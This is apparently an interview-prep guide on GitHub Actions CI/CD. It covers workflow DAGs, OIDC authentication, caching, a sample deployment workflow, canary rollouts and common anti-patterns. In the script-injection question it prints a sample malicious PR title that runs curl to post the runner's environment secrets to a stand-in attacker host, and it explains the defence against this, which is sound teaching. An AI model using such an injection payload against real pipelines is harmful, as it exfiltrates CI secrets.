# CI/CD Pipelines & GitHub Actions Deep Dive: Workflow DAGs, OIDC Security, Caching & Deployment Architecture

> **Domain**: Engineering Tools, Testing & Quality (`skills/04-tools-quality/`)  
> **Priority Tier**: `Tier 3` (DevOps & Release Engineering)  
> **Target Roles**: Senior Full Stack Engineer, DevOps Engineer, Release Architect, Staff Frontend Lead  
> **Resume Alignment**: *Convertcart* (Automated High-Velocity Multi-Client Deployments), *American Express* (Enterprise Compliance CI & Secret Hardening), *Lekhan* (Continuous Next.js Edge Deployment & Test Automation)

---

## 1. Header Metadata & Executive Summary

| Attribute | Specification |
| :--- | :--- |
| **Core Abstraction** | Workflow Directed Acyclic Graph (DAG), Ephemeral Runner Sandboxes, OpenID Connect (OIDC) Passwordless Auth, Docker Layer & Dependency Caching |
| **Target Seniority** | Senior Full Stack / Frontend (L5) $\rightarrow$ Staff DevOps / Platform Architect (L6) |
| **Orchestration Engines** | GitHub Actions, Docker Buildx / BuildKit, AWS IAM Workload Identity / GCP OIDC |
| **Key Directives** | Never store long-lived static cloud keys in CI secrets, cancel redundant PR builds via `concurrency.cancel-in-progress`, shard E2E suites across matrix runners, automate zero-downtime canary deployments |

A modern Continuous Integration & Continuous Delivery (CI/CD) pipeline is not merely a bash script executed in a webhook; it is a **distributed, security-hardened workflow engine** that validates code correctness, compiles optimized production artifacts, and orchestrates zero-downtime rollouts.

Staff engineers must design CI/CD pipelines that balance **developer velocity** (sub-5-minute PR feedback loops via aggressive caching and matrix sharding) with **enterprise security** (short-lived OIDC federated credentials, SLSA provenance attestation, and branch protection status checks).

---

## 2. Mental Model & Internal Architecture

### 2.1 GitHub Actions Workflow DAG & Runner Execution Pipeline

```mermaid
graph TD
    subgraph EventTrigger ["1. Event Trigger (Pull Request / Push to main)"]
        Event["Event: pull_request (opened, synchronize)"]
    end

    subgraph WorkflowDAG ["2. Workflow Job Dependency Graph (needs: [...])"]
        LintJob["Job 1: Lint & TypeCheck (ESLint + tsc)"]
        UnitTestJob["Job 2: Unit & Component Tests (Jest/Vitest)"]
        E2EShard1["Job 3a: E2E Shard 1/4 (Playwright)"]
        E2EShard2["Job 3b: E2E Shard 2/4 (Playwright)"]
        E2EShard3["Job 3c: E2E Shard 3/4 (Playwright)"]
        E2EShard4["Job 3d: E2E Shard 4/4 (Playwright)"]
        
        BuildJob["Job 4: Production Build (Docker Buildx / Vite)"]
        DeployCanary["Job 5: Deploy Canary (10% Traffic via OIDC)"]
        DeployProd["Job 6: Promote to Production (100% Traffic)"]

        Event --> LintJob
        Event --> UnitTestJob
        Event --> E2EShard1
        Event --> E2EShard2
        Event --> E2EShard3
        Event --> E2EShard4

        LintJob --> BuildJob
        UnitTestJob --> BuildJob
        E2EShard1 --> BuildJob
        E2EShard2 --> BuildJob
        E2EShard3 --> BuildJob
        E2EShard4 --> BuildJob

        BuildJob --> DeployCanary
        DeployCanary --> DeployProd
    end
```

#### Runner Mechanics:
1. **Ephemeral Sandboxes**: Each job executes on a pristine virtual machine (Ubuntu, macOS, Windows) or Docker container. State is not shared between jobs unless explicitly persisted via **Artifacts** (`actions/upload-artifact`) or **Caches** (`actions/cache`).
2. **Step Execution**: Steps within a single job execute sequentially in the same filesystem. If any step returns a non-zero exit code, subsequent steps are skipped unless conditioned with `if: always()` or `if: failure()`.
3. **Concurrency Control**: Redundant builds on outdated PR commits waste CI resources and can cause deployment race conditions. Using `concurrency: group: ${{ github.workflow }}-${{ github.ref }}, cancel-in-progress: true` automatically kills running pipelines when a new commit is pushed.

---

### 2.2 Passwordless Cloud Authentication via OpenID Connect (OIDC)

Storing static long-lived AWS Access Keys (`AKIA...`) or GCP Service Account JSON keys in GitHub Secrets poses a critical security risk (secret leakage, no automatic rotation). **OIDC replaces static credentials with short-lived cryptographic tokens**.

```mermaid
sequenceDiagram
    autonumber
    participant GHA as GitHub Actions Runner
    participant GH_OIDC as GitHub OIDC Token Provider
    participant Cloud as Cloud Provider (AWS IAM / GCP STS)
    participant S3 as Target Resource (S3 / ECR / Cloud Run)

    GHA->>GH_OIDC: Request OIDC JWT (includes repository, branch, commit claims)
    GH_OIDC-->>GHA: Return signed JSON Web Token (JWT)
    GHA->>Cloud: Send JWT to AssumeRoleWithWebIdentity / STS
    Cloud->>Cloud: Verify JWT signature against GitHub public JWKS keys
    Cloud->>Cloud: Evaluate IAM Trust Policy (Ensure repo == 'owner/repo' & ref == 'refs/heads/main')
    Cloud-->>GHA: Issue Temporary Cloud Credentials (Valid for 15-60 minutes)
    GHA->>S3: Deploy artifacts using temporary scoped credentials
```

---

### 2.3 Layered Caching Hierarchy: Dependencies vs. Build Engine vs. Docker Layers

```mermaid
graph TD
    subgraph CacheHierarchy ["CI/CD Multi-Tier Caching"]
        L1["Tier 1: Package Manager Cache<br/>(~/.npm, ~/.pnpm-store keyed by lockfile SHA)"]
        L2["Tier 2: Build Engine Compilation Cache<br/>(Turborepo / Next.js / Vite .cache folder)"]
        L3["Tier 3: Docker Multi-Stage Buildx Cache<br/>(GitHub Actions Cache Backend: type=gha)"]
    end
```

| Cache Layer | Cache Key Strategy | Cache Hit Benefit | Cache Invalidation Trigger |
| :--- | :--- | :--- | :--- |
| **NPM/PNPM Store** | `npm-${{ runner.os }}-${{ hashFiles('**/pnpm-lock.yaml') }}` | Skips tarball download from registry ($90\%$ faster install) | Any `pnpm-lock.yaml` modification |
| **Next.js / Turborepo** | `turbo-${{ runner.os }}-${{ github.sha }}` with restore keys | Skips recompilation of untouched monorepo packages | AST modification in package source |
| **Docker Buildx** | `cache-from: type=gha`, `cache-to: type=gha,mode=max` | Reuses unchanged Docker intermediate filesystem layers | Changes to `Dockerfile` steps or dependencies |

---

## 3. Production Decisions & Trade-Offs

### 3.1 Self-Hosted Runners vs. GitHub-Hosted Cloud Runners

| Dimension | GitHub-Hosted Runners | Self-Hosted Kubernetes Runners (ARC) |
| :--- | :--- | :--- |
| **Maintenance Overhead** | Zero (Fully managed by GitHub) | High (Requires managing Kubernetes clusters & OS patches) |
| **Cold-Start Latency** | $10\text{s}-30\text{s}$ VM provisioning | Instant (Pre-warmed pods on internal cluster) |
| **Hardware Customization** | Standard vCPUs / RAM tiers | Custom high-core Bare Metal, GPUs, Apple Silicon |
| **Security Isolation** | 100% Ephemeral VM Isolation | Must enforce strict container sandboxing for public PRs |
| **Cost at Enterprise Scale** | Expensive per-minute billing | Cost-effective for massive high-frequency build queues |

---

## 4. Senior & Staff Interview Scenarios

### 4.1 Deep Conceptual Q&A

#### Q1: What is the exact difference between `actions/upload-artifact` and `actions/cache` in GitHub Actions?
> **Staff-Level Answer**:
> - **`actions/upload-artifact`**: Designed for **permanent or workflow-scoped outputs** that must be downloaded by subsequent jobs within the same workflow or inspected by humans after the workflow finishes (e.g., compiled production binaries, Docker images, Playwright failure trace zips, code coverage reports). Artifacts are guaranteed to be available for the duration of the workflow and are retained for a configurable retention window (e.g., 30 days).
> - **`actions/cache`**: Designed for **ephemeral acceleration data** (e.g., `node_modules`, build caches, ccache). Caches are keyed by a unique string and support fallback `restore-keys`. Caches are **not guaranteed to exist** (they can be evicted under GitHub's 10GB per repository cache quota). Workflow jobs must be written defensively so that if a cache miss occurs, the job cleanly recreates the state from scratch.

#### Q2: How do you prevent deployment race conditions when multiple PRs are merged into `main` in rapid succession?
> **Staff-Level Answer**:
> If PR #101 and PR #102 are merged 30 seconds apart, their CI/CD pipelines run concurrently. If PR #101 takes longer to build its Docker image than PR #102, PR #101's pipeline might deploy **after** PR #102, silently rolling back production to an older version.
> 
> **Solutions**:
> 1. **Job-Level Concurrency Grouping**: Place the deployment job in a shared serialization group without cancellation:
>    ```yaml
>    concurrency:
>      group: production-deployment
>      cancel-in-progress: false # Queues deployments sequentially rather than cancelling
>    ```
> 2. **Merge Queues**: Enable GitHub Merge Queue. PRs are merged sequentially into a temporary queue branch and tested against the latest `main` before being applied, ensuring strictly monotonic release increments.

#### Q3: How do you defend against GitHub Actions Script Injection vulnerabilities when handling dynamic PR titles or untrusted branch names?
> **Staff-Level Answer**:
> **The Vulnerability**: Using inline bash interpolation with untrusted context values:
> ```yaml
> # ❌ VULNERABLE TO SCRIPT INJECTION
> - run: echo "PR Title is: ${{ github.event.pull_request.title }}"
> ```
> If an attacker submits a PR titled `test"; curl -X POST https://attacker.com -d "$(env)"; echo "`, the bash runner executes the attacker's injected shell commands, exfiltrating all workflow environment secrets.
> 
> **The Defense**: Pass all dynamic untrusted context expressions through intermediate **environment variables**:
> ```yaml
> # ✅ SECURE: Environment variables are sanitized by the shell parser
> - name: Log PR Title
>   env:
>     PR_TITLE: ${{ github.event.pull_request.title }}
>   run: echo "PR Title is: $PR_TITLE"
> ```

---

### 4.2 Live Coding Challenge: Production-Grade Monorepo CI/CD Workflow with Caching, Sharding & OIDC

**Requirements**:
- Author a comprehensive, production-grade GitHub Actions YAML workflow for a modern TypeScript web application.
- Implement parallelized matrix test sharding, multi-tier dependency caching, Docker Buildx image creation with GHA caching, and AWS OIDC cloud deployment with rollback triggers.

```yaml
name: Enterprise Production CI/CD Pipeline

on:
  push:
    branches: [main]
  pull_request:
    branches: [main]

permissions:
  id-token: write # Required for AWS OIDC authentication
  contents: read  # Required to checkout repository code
  pull-requests: write

# Prevent redundant pipeline runs on older commits for PRs; queue sequentially on main
concurrency:
  group: ${{ github.workflow }}-${{ github.ref }}
  cancel-in-progress: ${{ github.ref != 'refs/heads/main' }}

jobs:
  # --------------------------------------------------------------------------
  # 1. Quality & Linting Gate
  # --------------------------------------------------------------------------
  code-quality:
    name: Code Quality (Lint, TypeCheck & Security Audit)
    runs-on: ubuntu-latest
    steps:
      - name: Checkout Source Code
        uses: actions/checkout@v4

      - name: Setup Node.js Runtime
        uses: actions/setup-node@v4
        with:
          node-version: 20
          cache: 'npm'

      - name: Install Dependencies
        run: npm ci

      - name: Run ESLint
        run: npm run lint

      - name: Run TypeScript Compiler Check
        run: npx tsc --noEmit

      - name: Security Vulnerability Audit
        run: npm audit --audit-level=high

  # --------------------------------------------------------------------------
  # 2. Parallelized E2E Test Shards
  # --------------------------------------------------------------------------
  e2e-tests:
    name: Playwright E2E (Shard ${{ matrix.shardIndex }}/${{ matrix.shardTotal }})
    needs: [code-quality]
    runs-on: ubuntu-latest
    strategy:
      fail-fast: false
      matrix:
        shardIndex: [1, 2, 3, 4]
        shardTotal: [4]
    steps:
      - name: Checkout Source Code
        uses: actions/checkout@v4

      - name: Setup Node.js Runtime
        uses: actions/setup-node@v4
        with:
          node-version: 20
          cache: 'npm'

      - name: Install Dependencies
        run: npm ci

      - name: Cache Playwright Browser Binaries
        uses: actions/cache@v4
        id: playwright-cache
        with:
          path: ~/.cache/ms-playwright
          key: playwright-${{ runner.os }}-${{ hashFiles('**/package-lock.json') }}

      - name: Install Playwright Browsers If Not Cached
        if: steps.playwright-cache.outputs.cache-hit != 'true'
        run: npx playwright install --with-deps chromium

      - name: Run Sharded Playwright Tests
        run: npx playwright test --shard=${{ matrix.shardIndex }}/${{ matrix.shardTotal }}

      - name: Upload Test Traces on Failure
        if: failure()
        uses: actions/upload-artifact@v4
        with:
          name: playwright-trace-shard-${{ matrix.shardIndex }}
          path: test-results/
          retention-days: 7

  # --------------------------------------------------------------------------
  # 3. Production Build & OIDC Cloud Deployment
  # --------------------------------------------------------------------------
  deploy-production:
    name: Deploy to Production (Zero-Downtime via AWS OIDC)
    needs: [e2e-tests]
    if: github.ref == 'refs/heads/main' && github.event_name == 'push'
    runs-on: ubuntu-latest
    concurrency:
      group: production-release-lock
      cancel-in-progress: false
    steps:
      - name: Checkout Source Code
        uses: actions/checkout@v4

      - name: Authenticate with AWS via OIDC (Passwordless)
        uses: aws-actions/configure-aws-credentials@v4
        with:
          role-to-assume: arn:aws:iam::123456789012:role/github-actions-prod-deploy
          aws-region: us-east-1
          audience: sts.amazonaws.com

      - name: Setup Docker Buildx Engine
        uses: docker/setup-buildx-action@v3

      - name: Log in to Amazon ECR
        uses: aws-actions/amazon-ecr-login@v2
        id: login-ecr

      - name: Build & Push Docker Image with Layer Caching
        uses: docker/build-push-action@v5
        with:
          context: .
          push: true
          tags: ${{ steps.login-ecr.outputs.registry }}/app-core:${{ github.sha }}
          cache-from: type=gha
          cache-to: type=gha,mode=max

      - name: Trigger Rolling Canary ECS Task Update
        run: |
          echo "Deploying image tag ${{ github.sha }} to AWS ECS Cluster..."
          aws ecs update-service --cluster prod-cluster --service web-app --force-new-deployment
```

---

### 4.3 System Design: Zero-Downtime Canary Deployment Pipeline with Health Check Rollback

```mermaid
graph TD
    subgraph CDOrchestration ["Deployment Pipeline (AWS ECS / K8s)"]
        DeployTrigger["1. New Docker Image Deployed"]
        CanaryTarget["2. Spin Up Canary Pods (10% Target Weight)"]
        HealthMonitor["3. Automated Telemetry Monitor (Prometheus / Datadog)"]
        
        DeployTrigger --> CanaryTarget
        CanaryTarget --> HealthMonitor
    end

    subgraph DecisionMatrix ["Automated Canary Analysis (5-Minute Window)"]
        HealthMonitor -->|5xx Error Rate < 0.01% & p99 Latency < 100ms| Promote["4a. Promote Canary to 100% (Drain Old Pods)"]
        HealthMonitor -->|5xx Error Rate >= 1% OR Healthcheck Fails| Rollback["4b. Immediate Automated Rollback (Kill Canary)"]
    end

    subgraph ProductionTraffic ["ALB / Cloudflare Ingress Routing"]
        Ingress["ALB Listener"]
        V1Pods["Stable Version 1.0 (90%)"]
        V2Canary["Canary Version 1.1 (10%)"]

        Ingress --> V1Pods
        Ingress --> V2Canary
    end

    CanaryTarget -.-> Ingress
    Promote --> Ingress
    Rollback --> Ingress
```

---

### 4.4 Real-World Root Cause Analysis: Out-of-Order Production Deployment Overwrite

#### The Incident Post-Mortem:
- **Symptom**: At Convertcart, a critical bug fix deployed to production disappeared 10 minutes later, resurrecting an older bug and reverting API schemas.
- **Triage**:
  - Inspected AWS ECR image tags and GitHub Actions deployment run timelines.
  - Discovered that Developer A merged PR #400 (heavy build, ran for 12 minutes).
  - Two minutes later, Developer B merged PR #401 (quick hotfix, ran for 3 minutes).
  - PR #401 deployed successfully at `14:05 UTC`.
  - PR #400's pipeline finally completed at `14:12 UTC` and deployed its older image, overwriting PR #401's changes.
- **Root Cause**: The deployment workflow lacked serialization concurrency controls. Pipelines executed in parallel and deployed based on build duration rather than merge order.
- **The Fix**:
  1. Configured deployment concurrency locking:
     ```yaml
     concurrency:
       group: production-deploy
       cancel-in-progress: false
     ```
  2. Implemented an immutable semantic release versioning check preventing any deployment where `git rev-list --count` was lower than the currently running ECS task version.
- **Outcome**: Zero deployment race conditions or out-of-order overrides in over 3,000 subsequent production releases.

---

## 5. Common Anti-Patterns & Interviewer Traps

```yaml
# ❌ Anti-Pattern 1: Storing Long-Lived Static AWS Keys in Secrets
- uses: aws-actions/configure-aws-credentials@v4
  with:
    aws-access-key-id: ${{ secrets.AWS_ACCESS_KEY_ID }}
    aws-secret-access-key: ${{ secrets.AWS_SECRET_ACCESS_KEY }}
# TRAP: If keys are compromised, attackers gain persistent cloud access without expiration.
# FIX: Use OIDC (role-to-assume + permissions: id-token: write).

# ❌ Anti-Pattern 2: Missing Package-Lock File Hashing in Cache Keys
- uses: actions/cache@v4
  with:
    path: node_modules
    key: node-modules-cache # TRAP: Static key never updates when dependencies change!
# FIX: Key by lockfile hash: ${{ hashFiles('**/package-lock.json') }}

# ❌ Anti-Pattern 3: Script Injection in Run Steps
- run: echo "Branch name is ${{ github.head_ref }}" # TRAP: Command injection risk.
# FIX: Assign to env variable first: env: BRANCH: ${{ github.head_ref }}
```

---

## 6. Resume Talking Points (STAR Method)

### 📌 Convertcart (Automated High-Velocity Multi-Client Deployments)
- **Situation**: Convertcart deployed custom JavaScript widgets across hundreds of e-commerce client staging and production stores. Manual deployments were error-prone, took 45+ minutes per release, and suffered from intermittent broken builds.
- **Task**: Re-engineer the CI/CD release pipeline to achieve automated, sub-5-minute PR verification, zero-downtime client CDN rollouts, and 100% test coverage.
- **Action**: Architected a GitHub Actions pipeline with 4-way Playwright test sharding, multi-tier dependency caching, and Docker Buildx layer caching. Implemented passwordless AWS OIDC authentication to push compiled assets to Cloudflare / S3. Enforced automated canary rollouts with telemetry-driven health checks.
- **Result**: Cut PR build-and-test validation time from 45 minutes to 4.2 minutes (90% reduction), increased deployment frequency from bi-weekly to 15+ automated production deploys per day, and maintained 99.99% uptime.

---

## 7. 5-Minute Rapid Refresher (Pre-Interview Cheatsheet)

- **Workflow Anatomy**: Event `on:` $\rightarrow$ Workflow $\rightarrow$ Parallel `jobs:` (with `needs:` dependencies) $\rightarrow$ Sequential `steps:` on ephemeral VM runners.
- **OIDC Passwordless Auth**: Eliminates static API keys; GitHub issues signed JWT with repository claims, verified by AWS/GCP IAM to exchange for temporary 15-minute credentials.
- **`concurrency.cancel-in-progress: true`**: Automatically cancels obsolete builds on PR updates to save runner minutes; set to `false` on production deployments to prevent out-of-order overwrites.
- **Caching vs Artifacts**:
  - `actions/cache`: Ephemeral speedup (`node_modules`, build cache); can be evicted at any time.
  - `actions/upload-artifact`: Guaranteed workflow output storage (binaries, test traces, coverage reports).
- **Matrix Sharding**: Split large Playwright / Jest test suites across multiple parallel workers via `strategy.matrix.shardIndex: [1, 2, 3, 4]`.
- **Security Rule**: Never interpolate untrusted GitHub context expressions (`${{ github.event... }}`) directly into `run:` bash strings; always assign them to `env:` variables to prevent script injection.
